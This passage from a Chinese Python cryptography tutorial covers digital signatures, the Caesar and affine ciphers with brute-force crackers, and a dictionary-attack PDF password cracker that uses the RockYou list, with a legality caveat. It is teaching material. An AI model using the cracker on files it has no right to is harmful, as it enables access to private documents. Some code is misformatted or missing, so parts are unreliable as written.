3. **数据存储**：HMAC验证存储数据的完整性，防止未被察觉的篡改。在云环境中，HMAC常用于认证和验证上传、下载或存储数据的完整性。
4. **软件更新**：HMAC验证软件更新的真实性，确保用户接收来自发布者的正版更新。

### 结论

HMAC是现代密码学实践的基石，在效率与强安全性之间取得了平衡。随着我们进入下一节讨论数字签名，我们将看到数据完整性和来源认证原则如何在数字身份验证和文档签名中得到进一步应用与扩展。

## 5.3 数字签名

数字签名是一种将消息与发送者绑定的数学方案，确保消息未被篡改且源自声称的发送者。该过程涉及两个关键组件：

1. **签名密钥**：仅发送者知晓的私钥。
2. **验证密钥**：可与任何人共享以验证签名的公钥。

### 数字签名创建过程

1. **哈希处理**：消息通过密码学哈希函数，生成消息的唯一指纹或摘要。
2. **加密**：使用发送者的私钥加密该摘要。加密后的摘要即为数字签名。
3. **传输**：将签名消息和数字签名传输给接收者。

### 数字签名验证过程

1. **解密**：接收者使用发送者的公钥解密数字签名，获得原始摘要。
2. **重新哈希**：接收者使用与发送者相同的哈希函数对收到的消息重新进行哈希处理。
3. **比较**：接收者将重新哈希的摘要与从签名解密获得的摘要进行比较。若匹配，则认为消息真实且未被修改。

### 数字签名的应用

数字签名在各类安全敏感应用中扮演关键角色，包括：

1. **电子邮件安全**：数字签名确保电子邮件的真实性和完整性，防止未授权修改或发送方否认。
2. **软件分发**：数字签名验证软件更新和下载的真实性，保护用户免受恶意软件侵害。
3. **金融交易**：数字签名保障金融交易安全，防止支付指令被未授权更改，并确保财务记录的完整性。
4. **法律文件**：数字签名越来越多地用于签署法律文件，使电子版本具有与手写签名同等的法律效力。
5. **代码签名**：数字签名用于签署软件代码，确保代码未被篡改且源自可信来源。

### 数字签名的优势

数字签名提供了多项显著优势：

1. **真实性验证**：数字签名确认消息源自声称的发送者，防止冒充或伪造。
2. **数据完整性验证**：数字签名确保消息在传输过程中未被篡改，保留其原始内容。
3. **不可否认性**：数字签名提供了一种机制，使发送者可以证明其发送了消息，防止其否认参与行为。

数字签名已成为确保数字通信和交易安全与完整性的关键要素。它们通过提供验证真实性和完整性的强大机制，保护敏感信息并促进数字世界中的安全交互。现在，我们将学习如何在Python中生成和验证数字签名。希望您和我们一样充满期待！

## 5.4 在Python中生成和验证数字签名

好了，让我们重新投入编码！我们旅程的这一部分涉及使用Python创建和检查数字签名。还记得我们之前用RSA算法处理非对称加密吗？我们正进入类似的领域。不过这次，我们专注于数字签名。我们将使用私钥对消息进行签名，而不是进行非对称加密。然后，接收消息的人将使用我们的公钥来确认一切合法。

如果您尚未安装`cryptography`和`colorama`库，请执行：

```
$ pip install cryptography colorama
```

开始编码吧！打开一个新的Python文件，将其命名为`generate_and_verify_signatures.py`。

我们首先导入库：

```python
# Import the necessary modules for cryptography.
from cryptography.hazmat.primitives import hashes  # Import the hash function.
from cryptography.hazmat.primitives.asymmetric import padding  # Import the padding function.
from cryptography.hazmat.primitives.asymmetric import rsa  # Importing RSA cryptographic functions.
from colorama import init, Fore  # Import colorama for colored output.

init()  # Initialize colorama for terminal color formatting.
```

然后，我们使用RSA算法生成密钥（公钥和私钥），并声明要签名的消息：

```python
# Generate private and public keys using the RSA algorithm.
private_key = rsa.generate_private_key(  # Generate an RSA private key.
    public_exponent=65537,  # Set the public exponent for the key.
    key_size=2048  # Define the key size as 2048 bits.
)
public_key = private_key.public_key()  # Obtain the public key from the private key.

# Define the messages to be signed and used for verification.
message = b"Secret message to be signed"  # The first message to be signed.
message2 = b"Second Message that is not signed"  # A different, unsigned message for verification.
```

这里，与之前一样，生成了一个公钥指数为65537、密钥大小为2048位的RSA私钥。相应的公钥从该私钥中提取。

*请注意，这里有两个消息变量。我们不会对`message2`进行签名。定义该变量是为了在验证阶段，您可以将已签名的消息替换为`message2`，并观察结果的差异。*

接下来，我们对消息进行签名：

```python
# Sign the message using the private key.
signature = private_key.sign(
    message,  # Message to be signed.
```

padding.PSS(
    # 使用带有 SHA-256 哈希的 PSS 填充方案。
    mgf=padding.MGF1(hashes.SHA256()),  # 指定掩码生成函数。
    salt_length=padding.PSS.MAX_LENGTH  # 定义填充的盐值长度。
),
hashes.SHA256()  # 指定哈希算法为 SHA-256。
)

我们正在使用私钥对消息进行签名。它使用 [PSS（概率签名方案）](https://example.com) 进行填充，使用 SHA-256 进行哈希，并使用带有 SHA-256 的 [掩码生成函数 (MGF1)](https://example.com)。

最后，我们验证签名：

```
# 使用公钥验证签名。
try:
    public_key.verify(
        signature,  # 待验证的签名。
        message,  # 待验证的消息。
        # message2,  # 用于验证的另一条未签名消息。
        padding.PSS(  # 使用相同的填充和哈希算法。
            mgf=padding.MGF1(hashes.SHA256()),  # 指定掩码生成函数。
            salt_length=padding.PSS.MAX_LENGTH  # 定义填充的盐值长度。
        ),
        hashes.SHA256()  # 指定哈希算法为 SHA-256。
    )
    print(f"{Fore.GREEN}签名验证通过：消息是真实的。")  # 以绿色打印验证成功信息。
except Exception:
    print(f"{Fore.RED}签名验证失败：消息可能已被篡改。")  # 以红色打印验证失败信息。
```

在这里，我们尝试使用公钥验证签名。如果成功，它将打印一条绿色消息，表明签名已验证。如果失败（例如，如果消息被更改），它将捕获异常并打印一条红色消息，表明失败。

出于测试目的，在 `public_key.verify()` 函数内，将 `message` 变量替换为 `message2`，并注意你会得到 *签名验证失败* 的输出。这是因为该消息不是由我们签名的，因此无法验证。让我们运行我们的代码：

```
$ python generate_and_verify_signatures.py
```

![](img/726bdabf3ce47ebeeab4856974fc5e92_74_0.png)

### 5.5 章节总结

在本章中，我们学习了消息认证码 (MAC) 和数字签名。然后我们看到了如何在 Python 中生成和验证签名。在学习了所有这些关于密码学的概念之后，是时候应用我们的知识并构建一些实际项目了。是时候来点真格的了！

# 第 6 章：实用密码学项目

至此，你应该对密码学有了非常扎实的理解。结合本书讨论的所有概念，是时候构建一些很酷的项目了。正如我们之前告诉你的，我们看到的代码片段只是所讨论概念的实际实现。现在，我们将构建一些很酷的密码学项目。所以，泡杯咖啡，准备好动手编码吧！

## 6.1 凯撒密码

还有什么比回到过去更好的方式来开启我们的项目呢？

### 实现凯撒密码

在本节中，我们将学习如何实现凯撒密码。

凯撒密码，也称为凯撒移位或凯撒码，是密码学历史上最古老、最简单的加密技术之一。凯撒密码以罗马军事将领和政治家尤利乌斯·凯撒的名字命名，据信他在公元前 58-51 年左右使用这种方法与他的官员进行安全通信。尤利乌斯·凯撒使用这种密码来保护他的军事命令和信息的机密性。这使他能够在不被对手轻易理解的情况下传达敏感信息。聪明的家伙。

凯撒密码是一种替换密码。它涉及将明文中的每个字母在字母表中向下或向上移动固定数量的位置。这个移动被称为密钥。在原始的凯撒密码中，凯撒使用了向下移动 3 个位置的固定移位。这意味着 A 将被替换为 D，B 被替换为 E，依此类推。它在字母表中循环，因此 Z 在移位 3 后变为 C。

凯撒密码在当时提供了一定程度的安全性，但现在相对容易破解。由于只有 26 个可能的密钥可以尝试（因为密钥可以在 0 到 25 之间），暴力攻击可以很快揭示明文（原始消息/文本）。

既然我们知道凯撒密码是什么了，那就开始编码吧！

首先（一如既往），打开一个 Python 文件。将其命名为有意义的名称总是一个好习惯，例如 `caeser_cipher.py`。

导入必要的库：

```
python
import sys  # 用于系统相关操作的 sys 模块。
from colorama import Fore, init  # 导入 colorama 以实现彩色文本

init()  # 初始化 colorama 库以实现彩色文本。
```

接下来，我们创建一个实现凯撒密码的函数。根据前面的解释，目标是捕获用户的输入，并将每个字母字符按预定数量的位置进行移动。非字母字符（如数字）将保持不变。但是，如果希望将功能扩展到包括移动数字字符，请随意相应地修改代码。最初没有进行此调整是为了保持标准凯撒密码的完整性，因为将其更改为移动数字将偏离其传统定义。尽管如此，当前的实现允许轻松适应，包括在需要时移动数字：

```
python
def implement_caesar_cipher(message, key, decrypt=False):
    # 初始化一个空字符串来存储结果。
    result = ""
    # 遍历用户输入消息中的每个字符。
    for character in message:
        # 检查字符是否为字母。
        if character.isalpha():
            # 根据密钥确定移位量。即要移动的次数，例如 2,3,4....
            shift = key if not decrypt else -key
            # 检查字符是否为小写字母。
            if character.islower():
                # 对小写字母应用凯撒密码转换。
                result += chr(((ord(character) - ord('a') + shift) % 26) + ord('a'))
            else:
                # 对大写字母应用凯撒密码转换。
                result += chr(((ord(character) - ord('A') + shift) % 26) + ord('A'))
        else:
            # 保留非字母字符不变。
            result += character
    return result  # 返回加密或解密的结果。
```

接下来，我们从用户那里获取输入。我们将从用户那里获取两个输入。第一个是要加密的文本或消息，第二个是用户期望的移位长度（密钥）。

我们将确保密钥在 0 到 25 之间。也就是说，消息将在 0 到 25 个字符之间进行移位。这是因为只有 26 个字母。顺便说一句，将密钥设置为 0 意味着你不想应用任何移位。它将与输入文本保持相同。

```
# 提示用户输入要加密的文本
text_to_encrypt = input(f"{Fore.GREEN}[?] 请输入您的文本/消息： ")
# 提示用户指定移位长度（密钥）。
key = int(input(f"{Fore.GREEN}[?] 请指定移位长度： "))
# 检查指定的密钥是否在有效范围内（0 到 25）。
if key > 25 or key < 0:
    # 如果密钥超出范围，则显示错误消息。
    print(f"{Fore.RED}[!] 您的移位长度应在 0 到 25 之间 ")
    sys.exit()  # 如果密钥无效，则退出程序。
```

最后，我们加密用户的输入并打印加密版本：

```
# 使用指定的密钥加密用户的输入。
encrypted_text = implement_caesar_cipher(text_to_encrypt, key)
# 显示加密后的文本。
print(f"{Fore.GREEN}[+] {text_to_encrypt} {Fore.MAGENTA}已被加密为 {Fore.RED}{encrypted_text}")
```

就是这样！现在，让我们运行我们的代码：

```
$ python caesar_cipher.py
```

![](img/726bdabf3ce47ebeeab4856974fc5e92_78_0.png)

太棒了！加密后的消息是红色的。

请注意，从安全角度来看，今天使用凯撒密码是不可取的。这是因为只有 26 个密钥可以尝试。而且以我们今天拥有的计算能力，凯撒密码可以在几微秒内被破解。我们将在下一节中学习如何做到这一点。

凯撒密码有几个局限性，包括它容易受到频率分析的影响。在英文文本中，某些字母（如 E）比其他字母出现得更频繁，这使得通过分析密文更容易猜测密钥。此演示的目的是展示凯撒密码的历史意义，并告诉你它为更复杂的加密方法奠定了基础。它的替换原理在现代密码学中仍然具有重要意义。

### 破解凯撒密码

在上一节中，我们了解了凯撒密码以及如何在 Python 中实现它。现在，我们要转向另一面。我们将学习如何破解我们刚刚实现的代码。

现在我们知道，要实现凯撒密码，必须使用给定的偏移长度（密钥）将字符（字母）替换为其他字符。同样地，当试图破解凯撒密码时，我们只需要对所有可能的密钥（0-25）反向执行此过程。由于只有26个密钥（字母表），因此在当今的计算能力下，这个过程可以非常快速地完成。

这正是我们将在本节中实现的目标。编写这段代码的原因是为了展示凯撒密码的弱点。它在当时非常优秀且有用，但在今天，已经不那么有效了。那么，让我们开始吧！

打开一个Python文件，将其命名为`caesar_cipher_cracker.py`，并导入库，这次只需要`colorama`：

```python
# Import colorama for colorful text.
from colorama import Fore, init

init()
```

接下来，我们创建一个实现凯撒密码的函数。如前所述，破解凯撒密码基本上就是反向执行该过程。因此，我们首先实际实现凯撒密码，然后在未来的函数中反向（破解）它：

```python
# Define a function for Caesar cipher encryption.
def implement_caesar_cipher(text, key, decrypt=False):
    # Initialize an empty string to store the result.
    result = ""
    # Iterate through each character in the input text.
    for char in text:
        # Check if the character is alphabetical.
        if char.isalpha():
            # Determine the shift value using the provided key (or its negation for decryption).
            shift = key if not decrypt else -key
            # Check if the character is lowercase
            if char.islower():
                # Apply the Caesar cipher encryption/decryption formula
                # for lowercase letters.
                result += chr(((ord(char) - ord('a') + shift) % 26) +
                              ord('a'))
            else:
                # Apply the Caesar cipher encryption/decryption formula
                # for uppercase letters.
                result += chr(((ord(char) - ord('A') + shift) % 26) +
                              ord('A'))
        else:
            # If the character is not alphabetical, keep it as is e.g.
            # numbers, punctuation
            result += char
    # Return the result, which is the encrypted or decrypted text
    return result
```

接下来，我们创建一个函数来实现本程序的实际目的——破解凯撒密码。我们将通过遍历所有26个密钥，获取每个密钥对应的结果，并将其显示给用户来实现。这样，用户可以轻松地看到解密后的文本或消息：

```python
# Define a function for cracking the Caesar cipher.
def crack_caesar_cipher(ciphertext):
    # Iterate through all possible keys (0 to 25) as there 26 alphabets.
    for key in range(26):
        # Call the caesar_cipher function with the current key to decrypt
        # the text.
        decrypted_text = implement_caesar_cipher(ciphertext, key,
                                                 decrypt=True)
        # Print the result, showing the decrypted text for each key
        print(f"{Fore.RED}Key {key}: {decrypted_text}")
```

最后，我们实现接受用户输入的功能，即从用户那里获取要解密的文本。我们还将为此功能添加一个while循环，这样如果用户想要解密多个文本，就不必每次都重新运行程序：

```python
# Initiate a continuous loop so the program keeps running.
while True:
    # Accept user input.
    encrypted_text = input(f"{Fore.GREEN}[?] Please Enter the text/message to decrypt: ")

    # Check if user does not specify anything.
    if not encrypted_text:
        print(f"{Fore.RED}[-] Please specify the text to decrypt.")
    else:
        crack_caesar_cipher(encrypted_text)
```

我们完成了！你需要一段凯撒密码加密的文本来运行此代码。你可以直接复制你在上一节中加密的任何文本/消息：

```
$ python crack_caesar_cipher.py
```

```
C:\Users\muham\Documents\Cryptography With Python>python crack_caesar_cipher.py
[?] Please Enter the text/message to decrypt: Ixevzumxgvne cozn Veznut
Key 0: Ixevzumxgvne cozn Veznut
Key 1: Hwduytlwfumd bnym Udymts
Key 2: Gvctxskvetlc amxl Tcxlsr
Key 3: Fubswrjudskb zlwk Sbwkrq
Key 4: Etarvqitcrja ykvj Ravjqp
Key 5: Dszquphsbqiz xjui Qzuipo
Key 6: Cryptography with Python
Key 7: Bqxosnfqzogx vhsg Oxsgnm
Key 8: Apwnrmepynfw ugrf Nwrfml
Key 9: Zovmqlidoxmev tfqe Mvqelk
Key 10: Ynulpkcnwldu sepd Lupdkj
Key 11: Xmtkojbmvkct rdoc Ktocji
Key 12: Wlsjnialujbs qcnb Jsnbih
Key 13: Vkrimhzktiar pbma Irmahg
Key 14: Ujqhlgvjshzq oalz Hqlzgf
Key 15: Tipgkfxirgyp nzky Gpkyfe
Key 16: Shofjewhqfxo myjx Fojxed
Key 17: Rgneidvgpewn lxiw Eniwdc
Key 18: Qfmdhcufodvm kwhv Dmhvcb
Key 19: Pelcgbtencul jvgu Clguba
Key 20: Odkbfasdmbtk iuft Bkftaz
```

瞧！我们成功地找回了明文。*《Python密码学》*。就是这样。在这个程序中，我们成功地破解了凯撒密码！很酷，对吧？但快速问一下，你认为尤利乌斯·凯撒会对我们感到高兴吗？

## 6.2 仿射密码

既然我们已经玩完了凯撒密码，接下来我们将看看如何实现仿射密码，并用它来加密我们的明文或消息。

仿射密码的历史深深植根于古代世界，其最早的应用出现在古典密码学中。字母偏移的基本概念，类似于我们刚刚破解的[凯撒密码](https://example.com)，可以追溯到古罗马的尤利乌斯·凯撒。然而，仿射密码作为一种更先进的单表替换密码，通过伊斯兰黄金时代阿拉伯学者的贡献而获得了重要地位。

仿射密码是一种单表替换密码，这意味着它是一种通过将每个字母替换为另一个字母来加密明文的方法。仿射密码的关键特征是它使用一个简单的数学函数来执行替换。

仿射密码基于以下数学公式运行：

```
E(x) = (ax + b) mod m
```

其中：

-   $E(x)$ 是对应于明文字母 $(x)$ 的密文字母。
-   $(a)$ 和 $(b)$ 是密码的密钥组成部分。
-   $(m)$ 是字母表的大小（字母数量）。

对于英文字母表，$(m)$ 通常为26。$(a)$ 和 $(b)$ 的值必须选择使得 $(a)$ 和 $(m)$ 互质（即，它们除了1之外没有其他公因数）。这确保了明文中的每个字母都唯一地映射到密文中的一个字母。

要使用仿射密码加密一个字母，请遵循以下步骤：

1.  为明文字母分配一个数值。例如，你可以使用字母在字母表中的位置，A为0，B为1，依此类推。
2.  应用公式 $E(x) = ax + b \mod m$ 以获得密文数值。
3.  使用步骤1中相同的数值映射，将密文数值转换回字母。

解密过程涉及找到 $(a)$ 的模逆（如果存在），并使用它来反转加密过程。解密公式为：

$$D(y) = a^{-1}(y - b) \mod m$$

其中：

-   $D(y)$ 是对应于密文字母 $(y)$ 的解密字母。
-   $(a^{-1})$ 是 $(a)$ 的模逆，满足 $a \cdot a^{-1} = 1 \mod m$。

### 实现仿射密码

我知道这些方程式可能让你感到厌烦。但理解仿射密码的内部工作原理是必要的。让我们看看如何在Python中实现仿射密码。

打开一个新的Python文件并跟随操作：

```python
# Import necessary libraries.
import string
from colorama import init, Fore

# Initialise colorama.
init()
```

我期望你已经安装了`colorama`。如果没有，请使用pip安装。

string模块提供了一系列特定于字符串操作的常量和函数。它是Python标准库的一部分，其目的是为处理字符串提供便捷的工具。

接下来，我们创建一个函数，使用上面讨论的概念执行加密：

```python
# Function to perform Affine Cipher encryption.
def affine_encryption(plaintext, a, b):
    # Define the uppercase alphabet.
    alphabet = string.ascii_uppercase
    # Get the length of the alphabet
    m = len(alphabet)
    # Initialize an empty string to store the ciphertext.
    ciphertext = ''
    # Iterate through each character in the plaintext.
    for char in plaintext:
        # Check if the character is in the alphabet.
        if char in alphabet:
            # If it's an alphabet letter, encrypt it.
            # Find the index of the character in the alphabet.
            p = alphabet.index(char)
            # Apply the encryption formula: (a * p + b) mod m.
            c = (a * p + b) % m
            # Append the encrypted character to the ciphertext.
            ciphertext += alphabet[c]
        else:
            # If the character is not in the alphabet, keep it unchanged.
            ciphertext += char
    # Return the encrypted ciphertext.
    return ciphertext
```

在这个函数中，类似于我们之前讨论的，我们正在实现仿射密码。它非常简单。你可以阅读代码中的注释来了解每一行的作用。

最后，我们获取用户输入并执行加密：

### 破解仿射密码

在实现仿射密码之后，让我们学习如何破解它。

如果你没有阅读前一部分就直接跳到了这一节，下面的段落简要总结了仿射密码的工作原理。否则，你可以直接跳到代码部分。

在仿射密码中，加密过程包括将每个明文字母转换为其数值等价物，应用模仿射变换（$ax + b$），然后将结果转换回字母。解密则使用逆变换（$a^{-1}(x - b)$）来逆转此过程。我们将使用暴力破解法进行解密。

暴力破解是一种直接且穷举的方法，通过系统地尝试所有可能性来解决问题或尝试破解系统，直到找到正确的方案。在加密的上下文中，它指的是尝试所有可能的密钥或密码，直到发现正确的那个。我们将尝试所有可能的 $a$ 和 $b$ 的密钥组合，直到解密消息。而且因为只有26个字母，以我们目前的计算能力，这将花费不到一秒钟的时间。

要在代码中开始解密，我们首先导入必要的库：

```python
# Import the needed libraries.
import string
from colorama import Fore, init

# Initialise colorama.
init()
```

`string` 模块提供了一系列专门用于字符串操作的常量和函数。它是Python标准库的一部分，其目的是为处理字符串提供便捷的工具。

导入 `colorama` 是为了在终端上实现彩色输出。

接下来，我们创建一个函数来为我们找到[最大公约数](https://en.wikipedia.org/wiki/Greatest_common_divisor)：

```python
# Function to get Euclidean Algorithm.
def extended_gcd(a, b):
    """Extended Euclidean Algorithm to find the greatest common divisor
    and coefficients x, y such that ax + by = gcd(a, b)."""
    if a == 0:
        return (b, 0, 1)
    else:
        g, x, y = extended_gcd(b % a, a)
        return (g, y - (b // a) * x, x)
```

接下来，我们创建另一个函数来找到模逆元：

```python
# Function to get the modular Inverse
def modular_inverse(a, m):
    """Compute the modular multiplicative inverse of a modulo m.
    Raises an exception if the modular inverse does not exist."""
    g, x, y = extended_gcd(a, m)
    if g != 1:
        raise Exception('Modular inverse does not exist')
    else:
        return x % m
```

现在我们已经得到了GCD（最大公约数）和模逆元，我们可以继续创建一个执行实际解密的函数：

```python
# Function to decrypt our message.
def affine_decrypt(ciphertext, a, b):
    """Decrypt a message encrypted with the Affine Cipher using
    the given key components a and b."""
    alphabet = string.ascii_uppercase
    m = len(alphabet)
    plaintext = ''
    # Compute the modular multiplicative inverse of a.
    a_inv = modular_inverse(a, m)
    # Iterate through each character in the ciphertext.
    for char in ciphertext:
        # Check if the character is in the alphabet
        if char in alphabet:
            # If it's an alphabet letter, decrypt it.
            # Find the index of the character in the alphabet.
            c = alphabet.index(char)
            # Apply the decryption formula: a_inv * (c - b) mod m.
            p = (a_inv * (c - b)) % m
            # Append the decrypted character to the plaintext.
            plaintext += alphabet[p]
        else:
            # If the character is not in the alphabet, keep it unchanged.
            plaintext += char
    # Return the decrypted plaintext.
    return plaintext
```

最后，我们创建一个执行暴力破解的函数。这将通过生成a和b之间所有可能的密钥组合来实现。这是脆弱的，因为字母表中只有26个字母（如[实现项目](https://example.com)中所讨论的），所以可能的组合非常少：

```python
# Function to perform brute force attack.
def affine_brute_force(ciphertext):
    """Brute-force attack to find possible keys for an Affine Cipher
    and print potential decryptions for manual inspection."""
    alphabet = string.ascii_uppercase
    m = len(alphabet)
    # Iterate through possible values for a.
    for a in range(1, m):
        # Ensure a and m are coprime.
        if extended_gcd(a, m)[0] == 1:
            # Iterate through possible values for b.
            for b in range(0, m):
                # Decrypt using the current key.
                decrypted_text = affine_decrypt(ciphertext, a, b)
                # Print potential decryption for manual inspection.
                print(f"Key (a={a}, b={b}): {decrypted_text}")
```

```python
ciphertext = input(f"{Fore.GREEN}[?] Enter Message to decrypt: ")
# Perform a brute-force attack to find a potential decrypted message.
affine_brute_force(ciphertext)
```

就是这样！让我们运行我们的代码：

```
$ python affine_cipher_decrypt.py
```

```
C:\Users\muham\Documents\Projects>python affine_cipher_decrypt.py
[?] Enter Message to decrypt: DEPFAX
Key (a=1, b=0): DEPFAX
Key (a=1, b=1): CDOEZW
Key (a=1, b=2): BCNDYV
Key (a=1, b=3): ABMCXU
Key (a=1, b=4): ZALBWT
```

运行完成后，我们可以注意到（当我们手动扫描时）解密后的文本：

```
Key (a=3, b=6): ZIDRYX
Key (a=3, b=7): QZUIPO
Key (a=3, b=8): HQLZGF
Key (a=3, b=9): YHCQXW
Key (a=3, b=10): PYTHON
Key (a=3, b=11): GPKYFE
```

瞧！我们得到了明文；密钥是 a=3, b=10。

仿射密码不被视为一种强大的加密机制。获取密钥的组合很少（以今天的计算能力而言）。然而，这对于理解古典密码学和旧的加密技术很有好处。如前所述，它也可以用于谜题！

## 6.3 PDF锁定与破解

### 构建PDF文件锁

在这个项目中，我们将构建一个PDF锁。PDF，或称便携式文档格式，是由Adobe开发的一种文件格式，无论使用何种软件、硬件或操作系统来查看或打印，它都能保留文档的格式和布局。PDF文件可以包含文本、图像、链接和交互元素，使其成为共享文档的通用格式。

PDF被广泛用于各种目的，例如共享商业报告、电子书（如您正在阅读的这本）、表格和学术论文。它们也常用于分发需要完全按预期打印的文档。可以使用各种软件应用程序查看和编辑PDF，包括免费且广泛使用的PDF查看器Adobe Acrobat Reader。

有时我们可能将机密信息保存在PDF中，我们不希望任何人访问它。我们有一个选择是为文件设置密码保护。另一个选择显然是加密文件（我们将在本章后面看到）。但因为我们喜欢多样性，我们将看到另一种让文件远离不必要目光的方法。

对于这个程序，我们将使用PyPDF2进行PDF操作，例如读取和设置PDF密码。

安装：

```
$ pip install PyPDF2
```

然后，像往常一样，我们创建一个名为 `pdf_locker.py` 的Python文件。

进入代码部分，我们首先导入必要的库：

```python
# Import the necessary libraries
import PyPDF2, getpass # getpass is for getting password with some level of security
from colorama import Fore, init
# Initialize colorama for colored output
init()
```

`getpass` 用于以某种安全级别获取用户的密码，这样当用户在公共场所输入密码时，密码不会显示在屏幕上。

接下来，我们创建一个执行PDF锁定的函数：

```python
# Function to lock pdf
```

def lock_pdf(input_file, password):
    with open(input_file, 'rb') as file:
        # 创建一个PDF阅读器对象
        pdf_reader = PyPDF2.PdfReader(file)
        # 创建一个PDF写入器对象
        pdf_writer = PyPDF2.PdfWriter()
        # 将所有页面添加到写入器
        for page_num in range(len(pdf_reader.pages)):
            pdf_writer.add_page(pdf_reader.pages[page_num])
        # 使用提供的密码加密PDF
        pdf_writer.encrypt(password)
        # 将加密后的内容写回原文件
        with open(input_file, 'wb') as output_file:
            pdf_writer.write(output_file)

上面的 `lock_pdf()` 函数使用密码加密PDF文件，从而有效地锁定它。该函数以二进制读取模式打开输入的PDF文件，并创建一个PDF阅读器对象来读取文件内容，以及一个PDF写入器对象来写入加密内容。然后，它遍历原始PDF的每一页，将它们添加到写入器对象中，使用提供的密码加密PDF，并将加密后的内容写回原文件，从而有效地锁定PDF。

最后，我们收集用户的输入：

```
# 获取用户输入
input_pdf = input("Enter the path to the PDF file: ")
password = getpass.getpass("Enter the password to lock the PDF: ")
# 使用PyPDF2锁定PDF
print(f'{Fore.GREEN}[!] Please hold on for a few seconds..')
lock_pdf(input_pdf, password)
# 告知用户操作已完成
print(f"{Fore.GREEN}[+] PDF locked successfully.")
```

这就是全部内容。要运行我们的代码，请在您的目录中准备一个用于测试的PDF文件，或者指定PDF文件的绝对路径。

在运行此代码之前，请将您的密码存储在安全的位置或[密码管理器](https://example.com)中。出于测试目的，强烈建议创建要测试的PDF文件的副本，这样即使您不小心搞砸了，仍然有一个备份。

我正在使用我的 [Ethical-Hacking-With-Python.pdf](https://example.com) 电子书副本测试我的代码。请随意使用您选择的任何PDF，同时考虑所有注意事项：

```
$ python pdf_locker.py
Enter the path to the PDF file: Ethical-Hacking-With-Python.pdf
```

![](img/726bdabf3ce47ebeeab4856974fc5e92_92_0.png)

现在，当我尝试打开PDF时：

![](img/726bdabf3ce47ebeeab4856974fc5e92_92_1.png)

现在，没有密码任何人都无法打开我们的文件。然而，值得注意的是，如果您忘记了锁定文件的密码，您可能会永久失去对它的访问权限（除非密码很简单，可以被破解）。与在线应用程序不同，您无法通过点击**忘记密码**按钮轻松请求新密码。因此，请确保您通过将密码写下来并妥善保管，或使用密码管理器来存储密码。

### 构建PDF文件破解器

恢复（或破解）受密码保护的PDF文档在某些合法场景下可能是必要的，例如当关键文档的密码丢失或被遗忘时。然而，至关重要的是要理解，只有在您拥有或有权访问的文档上执行此活动才是合法的。

未经授权破解PDF文件是违法的。因此，本节的代码仅供教育目的，不应用于非法活动。您只应破解您有权访问的PDF。

首先，让我们安装 `PyMuPDF` 库：

```
$ pip install PyMuPDF tqdm
```

我们将使用 `tqdm` 库来打印漂亮的进度条。

### 执行暴力破解

打开一个名为 `pdf_cracker.py` 的新Python文件，并添加以下内容：

```
import fitz
from tqdm import tqdm

def crack_pdf(pdf_path, password_list):
    """使用密码列表破解PDF密码
    Args:
        pdf_path (str): PDF文件的路径
        password_list (list): 要尝试的密码列表
    Returns:
        [str]: 如果找到密码则返回密码，否则返回None"""
    # 打开PDF
    doc = fitz.open(pdf_path)
    # 遍历密码
    for password in tqdm(password_list, "Guessing password"):
        # 尝试使用密码打开
        if doc.authenticate(password):
            # 当找到密码时，authenticate返回非零值
            # 跳出循环并返回密码
            return password
```

我们正在创建一个 `crack_pdf()` 函数，它接受PDF路径和要猜测的密码列表，并对该列表执行暴力破解。

我们使用 `tqdm` 包装 `password_list`，以便可以打印进度条。在循环内部，我们使用 `Document.authenticate()` 来尝试密码。如果找到密码，此方法将返回一个非零值。

### 编写主代码

让我们编写主代码：

```
if __name__ == "__main__":
    import sys
    pdf_filename = sys.argv[1]
    wordlist_filename = sys.argv[2]
    # 加载密码列表
    with open(wordlist_filename, "r", errors="replace") as f:
        # 将所有密码读入列表
        passwords = f.read().splitlines()
    # 调用函数破解密码
    password = crack_pdf(pdf_filename, passwords)
    if password:
        print(f"[+] Password found: {password}")
    else:
        print("[!] Password not found")
```

在这里，我们使用 `sys` 模块从命令行获取PDF和字典文件的路径。之后，我们打开字典文件并传递 `errors="replace"`，以便我们可以将UTF-8编码不支持的字符替换为特殊字符；您也可以使用 `errors="ignore"` 来简单地忽略那些引发错误的行。

然后，我们将字典加载到 `passwords` 列表中，并调用我们的 `crack_pdf()` 函数。

### 运行代码

让我们运行代码：

```
$ python pdf_cracker.py foo-protected.pdf rockyou.txt
```

我正在使用一个受密码保护的 `foo-protected.pdf` 文档。您可以使用上一节的代码来锁定您的示例PDF文档。

对于字典，您可以使用您在互联网上找到的任何字典。为了演示目的，我使用的是RockYou列表，您可以从[这里](https://www.google.com)获取。

我的PDF文档的密码原本在RockYou字典的开头。所以，我将它移到了末尾，以查看暴力破解的速度。以下是输出：

```
Guessing password:  90%|██████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████